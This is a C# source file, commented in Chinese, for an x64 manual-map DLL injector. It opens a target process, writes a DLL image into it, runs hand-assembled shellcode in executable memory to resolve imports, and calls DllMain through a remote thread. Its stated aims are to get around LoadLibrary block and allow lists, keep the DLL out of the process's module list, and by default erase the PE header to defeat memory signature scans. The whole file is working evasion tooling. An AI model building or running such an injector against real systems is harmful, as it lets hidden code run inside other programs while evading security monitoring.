// ManualMap.cs — x64 手动映射 DLL 注入器（不走 LoadLibrary 远程线程，脱离 PEB 模块链表，绕过对 LoadLibrary 的黑/白名单拦截）
using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

class ManualMap {
    [DllImport("kernel32.dll", SetLastError=true)] static extern IntPtr OpenProcess(int a, bool b, int pid);
    [DllImport("kernel32.dll", SetLastError=true)] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr addr, uint size, uint type, uint prot);
    [DllImport("kernel32.dll", SetLastError=true)] static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int size, out int w);
    [DllImport("kernel32.dll", SetLastError=true)] static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int size, out int r);
    [DllImport("kernel32.dll", SetLastError=true)] static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, uint stack, IntPtr start, IntPtr param, uint flags, out uint tid);
    [DllImport("kernel32.dll")] static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] static extern bool GetExitCodeThread(IntPtr h, out uint code);
    [DllImport("kernel32.dll")] static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] static extern IntPtr CreateToolhelp32Snapshot(uint flags, uint pid);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)] static extern bool Module32First(IntPtr s, ref MODULEENTRY32 me);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)] static extern bool Module32Next(IntPtr s, ref MODULEENTRY32 me);
    [DllImport("kernel32.dll", SetLastError=true)] static extern bool VirtualProtectEx(IntPtr h, IntPtr addr, uint size, uint newProt, out uint oldProt);

    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
    struct MODULEENTRY32 {
        public uint dwSize; public uint th32ModuleID; public uint th32ProcessID; public uint GlblcntUsage; public uint ProccntUsage;
        public IntPtr modBaseAddr; public uint modBaseSize; public IntPtr hModule;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=256)] public string szModule;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=260)] public string szExePath;
    }

    static IntPtr ph;
    static byte[] RB(long a, int n) { byte[] b = new byte[n]; int r; ReadProcessMemory(ph, (IntPtr)a, b, n, out r); return b; }

    static long FindModBase(int pid, string name) {
        IntPtr snap = CreateToolhelp32Snapshot(0x18u, (uint)pid);
        MODULEENTRY32 me = new MODULEENTRY32(); me.dwSize = (uint)Marshal.SizeOf(typeof(MODULEENTRY32));
        long res = 0;
        if (Module32First(snap, ref me)) {
            do { if (string.Equals(me.szModule, name, StringComparison.OrdinalIgnoreCase)) { res = me.modBaseAddr.ToInt64(); break; } } while (Module32Next(snap, ref me));
        }
        CloseHandle(snap);
        return res;
    }

    static long GetExportRvaFromBytes(byte[] exp, long expBaseRva, string name) {
        int nn = BitConverter.ToInt32(exp, 24);
        int aof = BitConverter.ToInt32(exp, 28) - (int)expBaseRva;
        int aon = BitConverter.ToInt32(exp, 32) - (int)expBaseRva;
        int aoo = BitConverter.ToInt32(exp, 36) - (int)expBaseRva;
        for (int i = 0; i < nn && i < 20000; i++) {
            int idx = aon + i * 4; if (idx < 0 || idx + 4 > exp.Length) continue;
            int nrva = BitConverter.ToInt32(exp, idx);
            long offL = nrva - expBaseRva;
            if (offL < 0 || offL + 2 > exp.Length) continue;
            int off = (int)offL; int len = 0;
            while (off + len < exp.Length && exp[off + len] != 0 && len < 128) len++;
            string nm = Encoding.ASCII.GetString(exp, off, len);
            if (nm == name) {
                short ord = BitConverter.ToInt16(exp, aoo + i * 2);
                return BitConverter.ToInt32(exp, aof + ord * 4);
            }
        }
        return 0;
    }

    // x64 导入解析 shellcode：传入参数指针 p：结构 [llW(8)][gpa(8)][recPtr(8)]，rec 为 [dllW*(8)][func*(8)][iatSlot*(8)]，以 dllW==0 结束
    static byte[] BuildImportShellcode() {
        var ms = new MemoryStream();
        // push rbx, rsi, rdi, r12, r13; sub rsp, 0x20
        ms.Write(new byte[] { 0x53, 0x56, 0x57, 0x41, 0x54, 0x41, 0x55, 0x48, 0x83, 0xEC, 0x20 }, 0, 11);
        ms.Write(new byte[] { 0x48, 0x8B, 0x19 }, 0, 3); // mov rbx, [rcx] -> records ptr
        int loop = (int)ms.Length;
        ms.Write(new byte[] { 0x48, 0x8B, 0x0B, 0x48, 0x85, 0xC9 }, 0, 6); // mov rcx,[rbx]; test rcx,rcx
        ms.WriteByte(0x0F); ms.WriteByte(0x84); int jzEnd = (int)ms.Length; ms.Write(new byte[4], 0, 4);
        // call LoadLibraryW: load [rcx_from_stack]? Put llW address via movabs rax, imm64
        // caller patches imm64 at marker positions: we pass addresses in header instead: [p+8]=llW [p+16]=gpa -> store in r12/r13 at start
        // rebuild cleanly below
        ms = new MemoryStream();
        ms.Write(new byte[] { 0x53, 0x56, 0x57, 0x41, 0x54, 0x41, 0x55, 0x48, 0x83, 0xEC, 0x20 }, 0, 11);
        ms.Write(new byte[] { 0x48, 0x89, 0xCE }, 0, 3);      // mov rsi, rcx (header ptr)
        ms.Write(new byte[] { 0x4C, 0x8B, 0x66, 0x08 }, 0, 4);// mov r12, [rsi+8] (LoadLibraryW)
        ms.Write(new byte[] { 0x4C, 0x8B, 0x6E, 0x10 }, 0, 4);// mov r13, [rsi+16] (GetProcAddress)
        ms.Write(new byte[] { 0x48, 0x8B, 0x1E }, 0, 3);      // mov rbx, [rsi] (records)
        loop = (int)ms.Length;
        ms.Write(new byte[] { 0x48, 0x8B, 0x0B, 0x48, 0x85, 0xC9 }, 0, 6);
        ms.WriteByte(0x0F); ms.WriteByte(0x84); jzEnd = (int)ms.Length; ms.Write(new byte[4], 0, 4); // jz end
        ms.Write(new byte[] { 0x41, 0xFF, 0xD4 }, 0, 3);      // call r12 LoadLibraryW
        ms.Write(new byte[] { 0x48, 0x85, 0xC0 }, 0, 3);      // test rax,rax
        ms.WriteByte(0x0F); ms.WriteByte(0x84); int jzNext = (int)ms.Length; ms.Write(new byte[4], 0, 4); // jz next
        ms.Write(new byte[] { 0x48, 0x89, 0xC1, 0x48, 0x8B, 0x53, 0x08 }, 0, 7); // mov rcx,rax; mov rdx,[rbx+8]
        ms.Write(new byte[] { 0x41, 0xFF, 0xD5 }, 0, 3);      // call r13 GetProcAddress
        ms.Write(new byte[] { 0x48, 0x8B, 0x4B, 0x10, 0x48, 0x89, 0x01 }, 0, 7); // mov rcx,[rbx+16]; mov [rcx],rax
        int next = (int)ms.Length;
        ms.Write(new byte[] { 0x48, 0x83, 0xC3, 0x18 }, 0, 4);// add rbx,24
        int jmpPos = (int)ms.Length;
        int relLoop = loop - (jmpPos + 5);
        ms.WriteByte(0xE9); ms.Write(BitConverter.GetBytes(relLoop), 0, 4);
        int end = (int)ms.Length;
        byte[] body = ms.ToArray();
        BitConverter.GetBytes(end - jzEnd - 4).CopyTo(body, jzEnd);
        BitConverter.GetBytes(next - jzNext - 4).CopyTo(body, jzNext);
        ms = new MemoryStream();
        ms.Write(body, 0, body.Length);
        // mov rax, 1; add rsp,0x20; pop r13,r12,rdi,rsi,rbx; ret
        ms.Write(new byte[] { 0xB8, 0x01, 0x00, 0x00, 0x00, 0x48, 0x83, 0xC4, 0x20, 0x41, 0x5D, 0x41, 0x5C, 0x5F, 0x5E, 0x5B, 0xC3 }, 0, 17);
        return ms.ToArray();
    }

    static string Inject(int pid, string dllPath, bool eraseHeader) {
        byte[] raw = File.ReadAllBytes(dllPath);
        int pe = BitConverter.ToInt32(raw, 0x3c), opt = pe + 24;
        ushort mach = BitConverter.ToUInt16(raw, pe + 4);
        if (mach != 0x8664) return "NOT_X64_DLL mach=0x" + mach.ToString("X");
        ushort ns = BitConverter.ToUInt16(raw, pe + 6), optsz = BitConverter.ToUInt16(raw, pe + 20);
        uint sizeImg = BitConverter.ToUInt32(raw, opt + 56), entryRva = BitConverter.ToUInt32(raw, opt + 16);
        uint sizeHdr = BitConverter.ToUInt32(raw, opt + 60);
        long imgBasePref = BitConverter.ToInt64(raw, opt + 24);

        ph = OpenProcess(0x1F0FFF, false, pid);
        if (ph == IntPtr.Zero) return "OpenProcess fail err=" + Marshal.GetLastWin32Error();

        long kbase = FindModBase(pid, "kernel32.dll");
        // 先在远端用 Toolhelp 读 kernel32 导出 RVA：直接本地解析 kernel32 文件（System32\kernel32.dll 磁盘版本 RVA 一致）
        string k32path = Environment.GetFolderPath(Environment.SpecialFolder.System) + @"\kernel32.dll";
        // ARM64 Windows 的 System32 kernel32.dll 是 ARM64 版！必须用目标进程内存里的 x64 kernel32 导出表
        byte[] hdrBuf = RB(kbase, 8192);
        int kpe = BitConverter.ToInt32(hdrBuf, 0x3c);
        int expRva = BitConverter.ToInt32(hdrBuf, kpe + 24 + 112);
        byte[] expBuf = new byte[262144]; int rr; ReadProcessMemory(ph, (IntPtr)(kbase + expRva), expBuf, expBuf.Length, out rr);
        long llRva = GetExportRvaFromBytes(expBuf, expRva, "LoadLibraryW");
        long gpaRva = GetExportRvaFromBytes(expBuf, expRva, "GetProcAddress");
        long llW = kbase + llRva, gpa = kbase + gpaRva;

        long remoteBase = VirtualAllocEx(ph, IntPtr.Zero, sizeImg, 0x3000, 0x04).ToInt64(); // RW
        if (remoteBase == 0) return "VirtualAllocEx fail err=" + Marshal.GetLastWin32Error();

        byte[] img = new byte[sizeImg];
        Array.Copy(raw, 0, img, 0, (int)sizeHdr);
        int sec = opt + optsz;
        for (int i = 0; i < ns; i++) {
            int o = sec + i * 40;
            uint vs = BitConverter.ToUInt32(raw, o + 8), va = BitConverter.ToUInt32(raw, o + 12), rs = BitConverter.ToUInt32(raw, o + 16), ro = BitConverter.ToUInt32(raw, o + 20);
            uint c = Math.Max(vs, rs); if (c == 0) continue;
            byte[] buf = new byte[c];
            if (rs > 0 && (long)ro + rs <= raw.Length) Array.Copy(raw, (int)ro, buf, 0, (int)rs);
            Array.Copy(buf, 0, img, (int)va, (int)c);
        }

        long delta = remoteBase - imgBasePref;
        int relRva = BitConverter.ToInt32(raw, opt + 112 + 40), relSize = BitConverter.ToInt32(raw, opt + 112 + 44);
        if (relRva != 0 && delta != 0) {
            int rp = relRva;
            while (rp < relRva + relSize && rp + 8 <= img.Length) {
                int page = BitConverter.ToInt32(img, rp), bsz = BitConverter.ToInt32(img, rp + 4);
                if (bsz < 8) break;
                int cnt = (bsz - 8) / 2;
                for (int k = 0; k < cnt; k++) {
                    ushort ent = BitConverter.ToUInt16(img, rp + 8 + k * 2);
                    int type = ent >> 12, off = ent & 0xfff;
                    if (type == 10 && page + off + 8 <= img.Length) { BitConverter.GetBytes(BitConverter.ToInt64(img, page + off) + delta).CopyTo(img, page + off); }
                    else if (type == 3 && page + off + 4 <= img.Length) { BitConverter.GetBytes(BitConverter.ToUInt32(img, page + off) + (uint)delta).CopyTo(img, page + off); }
                }
                rp += bsz;
            }
        }

        // 先把镜像（含原始 IAT）写入远端
        int wr;
        WriteProcessMemory(ph, (IntPtr)remoteBase, img, img.Length, out wr);

        // 构建导入解析记录（在远端直接调用 LoadLibraryW + GetProcAddress 并回填远端 IAT）
        long stubBase = VirtualAllocEx(ph, IntPtr.Zero, 0x100000, 0x3000, 0x40).ToInt64(); // RWX
        byte[] code = BuildImportShellcode();
        WriteProcessMemory(ph, (IntPtr)stubBase, code, code.Length, out wr);

        var recMs = new MemoryStream();
        var strMs = new MemoryStream();
        long recPtr = stubBase + 0x200;
        long strPtr = stubBase + 0x20000;
        long strOff = 0;
        Func<byte[], long> addStr = (b) => { long o = strOff; strMs.Write(b, 0, b.Length); strOff += b.Length; long pad = (8 - strOff % 8) % 8; for (int z = 0; z < pad; z++) strMs.WriteByte(0); strOff += pad; return o; };

        int impRva = BitConverter.ToInt32(raw, opt + 112 + 8);
        int impCount = 0;
        int p = impRva;
        while (true) {
            int oft = BitConverter.ToInt32(img, p), nameRva = BitConverter.ToInt32(img, p + 12), firstThunk = BitConverter.ToInt32(img, p + 16);
            if (nameRva == 0) break;
            int sEnd = Array.IndexOf(img, (byte)0, nameRva);
            string dllName = Encoding.ASCII.GetString(img, nameRva, sEnd - nameRva);
            long dllStrOff = addStr(Encoding.Unicode.GetBytes(dllName + "\0"));
            int idx = 0;
            while (true) {
                long val = BitConverter.ToInt64(img, (oft != 0 ? oft : firstThunk) + idx * 8);
                if (val == 0) break;
                long fnVal;
                if ((val & (1L << 63)) != 0) {
                    fnVal = val & 0xffff;
                } else {
                    int fs = (int)val + 2, fe = Array.IndexOf(img, (byte)0, fs);
                    int fl = fe - fs; byte[] nb = new byte[fl + 1]; Array.Copy(img, fs, nb, 0, fl);
                    fnVal = strPtr + addStr(nb);
                }
                byte[] r = new byte[24];
                BitConverter.GetBytes(strPtr + dllStrOff).CopyTo(r, 0);
                BitConverter.GetBytes(fnVal).CopyTo(r, 8);
                BitConverter.GetBytes(remoteBase + firstThunk + idx * 8).CopyTo(r, 16);
                recMs.Write(r, 0, 24);
                impCount++; idx++;
            }
            p += 20;
        }
        byte[] recs = recMs.ToArray();
        WriteProcessMemory(ph, (IntPtr)recPtr, recs, recs.Length, out wr);
        byte[] strs = strMs.ToArray();
        WriteProcessMemory(ph, (IntPtr)strPtr, strs, strs.Length, out wr);
        // 头部：[recPtr(8)][llW(8)][gpa(8)] 放 stubBase+0x100
        long hdrAddr = stubBase + 0x100;
        byte[] hdrBlock = new byte[24];
        BitConverter.GetBytes(recPtr).CopyTo(hdrBlock, 0);
        BitConverter.GetBytes(llW).CopyTo(hdrBlock, 8);
        BitConverter.GetBytes(gpa).CopyTo(hdrBlock, 16);
        WriteProcessMemory(ph, (IntPtr)hdrAddr, hdrBlock, 24, out wr);

        uint tid;
        IntPtr th = CreateRemoteThread(ph, IntPtr.Zero, 0, (IntPtr)stubBase, (IntPtr)hdrAddr, 0, out tid);
        if (th == IntPtr.Zero) return "ImportThread fail err=" + Marshal.GetLastWin32Error();
        WaitForSingleObject(th, 30000);
        uint exitCode = 0; GetExitCodeThread(th, out exitCode);
        CloseHandle(th);
        if (exitCode != 1) return "ImportResolve failed exit=" + exitCode + " impCount=" + impCount;

        // 调用 DllMain(base, DLL_PROCESS_ATTACH=1, NULL)
        byte[] callDll = BuildCallDllMain(remoteBase, entryRva);
        WriteProcessMemory(ph, (IntPtr)stubBase, callDll, callDll.Length, out wr);
        th = CreateRemoteThread(ph, IntPtr.Zero, 0, (IntPtr)stubBase, IntPtr.Zero, 0, out tid);
        if (th == IntPtr.Zero) return "DllMainThread fail err=" + Marshal.GetLastWin32Error();
        WaitForSingleObject(th, 60000);
        uint mmret = 0; GetExitCodeThread(th, out mmret);
        CloseHandle(th);

        // 按节设置内存保护（尽量接近正常加载器）
        for (int i = 0; i < ns; i++) {
            int o = sec + i * 40;
            uint va = BitConverter.ToUInt32(raw, o + 12), vs = BitConverter.ToUInt32(raw, o + 8);
            uint chars = BitConverter.ToUInt32(raw, o + 36);
            uint prot = 0x04;
            bool x = (chars & 0x20000000) != 0, r = (chars & 0x40000000) != 0, w = (chars & 0x80000000) != 0;
            if (x && r && w) prot = 0x40; else if (x && r) prot = 0x20; else if (x) prot = 0x10; else if (r && w) prot = 0x04; else if (r) prot = 0x02;
            uint oldP; VirtualProtectEx(ph, (IntPtr)(remoteBase + va), vs > 0 ? vs : 0x1000, prot, out oldP);
        }

        if (eraseHeader) {
            byte[] zeros = new byte[sizeHdr]; WriteProcessMemory(ph, (IntPtr)remoteBase, zeros, zeros.Length, out wr);
        }
        return "MM_OK HMODULE=0x" + remoteBase.ToString("X") + " DllMainRet=" + mmret + " imp=" + impCount;
    }

    static byte[] BuildCallDllMain(long baseAddr, uint epRva) {
        // sub rsp,0x28; mov rcx, base; mov edx,1; xor r8d,r8d; movabs rax, entry; call rax; add rsp,0x28; ret
        using (var ms = new MemoryStream()) {
            ms.WriteByte(0x48); ms.WriteByte(0x83); ms.WriteByte(0xEC); ms.WriteByte(0x28);
            ms.WriteByte(0x48); ms.WriteByte(0xB9); ms.Write(BitConverter.GetBytes(baseAddr), 0, 8);
            ms.WriteByte(0xBA); ms.Write(new byte[] { 1, 0, 0, 0 }, 0, 4);
            ms.Write(new byte[] { 0x45, 0x31, 0xC0 }, 0, 3);
            ms.Write(new byte[] { 0x48, 0xB8 }, 0, 2); ms.Write(BitConverter.GetBytes(baseAddr + epRva), 0, 8);
            ms.WriteByte(0xFF); ms.WriteByte(0xD0);
            ms.Write(new byte[] { 0x48, 0x83, 0xC4, 0x28, 0xC3 }, 0, 5);
            return ms.ToArray();
        }
    }

    static void Main(string[] args) {
        if (args.Length < 2) { Console.WriteLine("usage: manualmap.exe <pid> <dll_path> [erase_header=1]"); return; }
        int pid = int.Parse(args[0]); string path = Path.GetFullPath(args[1]);
        bool erase = args.Length < 3 || args[2] != "0"; // 默认抹掉 MZ/PE 头防止扫内存特征；如需保留可传 0
        Console.WriteLine(Inject(pid, path, erase));
    }
}
